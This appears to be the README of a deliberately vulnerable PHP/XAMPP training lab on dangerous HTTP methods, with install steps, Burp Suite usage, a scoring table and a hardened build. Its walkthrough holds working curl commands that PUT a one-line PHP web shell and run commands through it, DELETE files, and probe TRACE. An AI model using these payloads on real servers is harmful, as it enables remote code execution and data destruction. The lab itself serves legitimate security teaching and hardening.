# NullTack — Dangerous HTTP Methods Lab

**Hack to Learn. Learn to Defend.**

A deliberately vulnerable PHP/XAMPP target for practising **HTTP method exploitation**
— uploading a web shell via `PUT`, unauthorised `DELETE`, Cross-Site Tracing via `TRACE`
— then locking it all down with the included **hardened build**. Companion to the NullTack
article *Exploiting Dangerous HTTP Methods in Web Applications* (see [`docs/`](docs/)).

> ⚠️ **Authorised use only.** This app is insecure *by design*. Run it on `localhost` / a
> private lab network only. The endpoint refuses any request from a public IP. Never deploy it
> anywhere reachable by others. You attack **your own** instance.

**Author:** Anmar (AnmaR) · **NullTack** — nulltack.com
**Tested on:** Kali Linux, PHP 8.4 — all six tasks pass; Nmap `http-methods` flags PUT/DELETE/TRACE/PATCH.

![Demo — enumerate, PUT a web shell to RCE, then DELETE](docs/demo.gif)

![NullTack Dangerous HTTP Methods Lab — dashboard](docs/screenshot-dashboard.png)

---

## Install (XAMPP)

1. Copy the `nulltack-http-methods-lab` folder into your web root:
   - Windows: `C:\xampp\htdocs\` · macOS: `/Applications/XAMPP/htdocs/` · Linux: `/opt/lampp/htdocs/`
2. Start **Apache**.
3. Open `http://localhost/nulltack-http-methods-lab/`.

No database needed. PHP 7.4+ / 8.x. Quick run without XAMPP: `php -S 0.0.0.0:8000` from the parent folder.

---

## Using Burp Suite

The target answers loopback **and** private LAN/VM ranges (`10.x`, `172.16–31.x`, `192.168.x`),
so you can proxy through Burp whether the app runs on `localhost` or in a VM. Public IPs are refused.

1. Proxy your browser (or `curl -x http://127.0.0.1:8080`) through Burp at `127.0.0.1:8080`.
2. Add `http://<TARGET_IP>/nulltack-http-methods-lab/` to **Target → Scope**.
3. Intercept a `GET`, then **right-click → Change request method** to switch it to PUT / DELETE / OPTIONS / TRACE.
4. Send to **Repeater** (`Ctrl+R`) to edit the body and resource name and replay.

Name the resource either way: path form `PUT /api.php/shell.php` **or** query form `PUT /api.php?r=shell.php`
(use the query form if XAMPP ignores `AcceptPathInfo`).

---

## Quick walkthrough

```bash
B=http://<TARGET_IP>/nulltack-http-methods-lab

# 1. Enumerate
curl -i -X OPTIONS $B/api.php/test

# 2. PUT a web shell, then run a command
curl -i -X PUT --data '<?php echo shell_exec($_GET["c"]); ?>' $B/api.php/shell.php
curl "$B/uploads/shell.php?c=whoami"

# 3. DELETE a resource
curl -i -X PUT --data 'victim' $B/api.php/report.txt
curl -i -X DELETE $B/api.php/report.txt

# 4. TRACE / XST
curl -i -X TRACE -H "X-Secret: xst" $B/api.php/

# 5. Reset the lab
curl $B/reset.php
```

Then repeat 2–4 against `hardened/index.php` and watch them return **405**.

---

## Layout

| Path | Role |
|---|---|
| `index.php` | Branded dashboard, enabled-method table, the six graded tasks |
| `api.php` | **Vulnerable** endpoint — PUT / DELETE / OPTIONS / TRACE / POST / GET |
| `_guard.php` | Lab safety guard — answers loopback + private ranges only |
| `uploads/` | Sandbox where PUT/POST write (web shells land here) |
| `reset.php` | Clears `/uploads` to re-run the lab clean |
| `hardened/` | The fixed build + the exact Apache/Nginx config that closes each hole |
| `docs/` | The source article and the instructor worksheet |

---

## Scoring (out of 100)

| Task | Points |
|---|---|
| 1 — Enumerate methods | 15 |
| 2 — PUT web shell + RCE | 30 |
| 3 — DELETE a resource | 20 |
| 4 — TRACE / XST | 15 |
| 5 — Reason about CONNECT | 10 |
| 6 — Harden it | 10 |
| **Total** | **100** |

Full worksheet: [`docs/worksheet.md`](docs/worksheet.md).

---

Created by **Anmar (AnmaR)** for **NullTack**.
© 2026 NullTack — nulltack.com · For authorised use only.
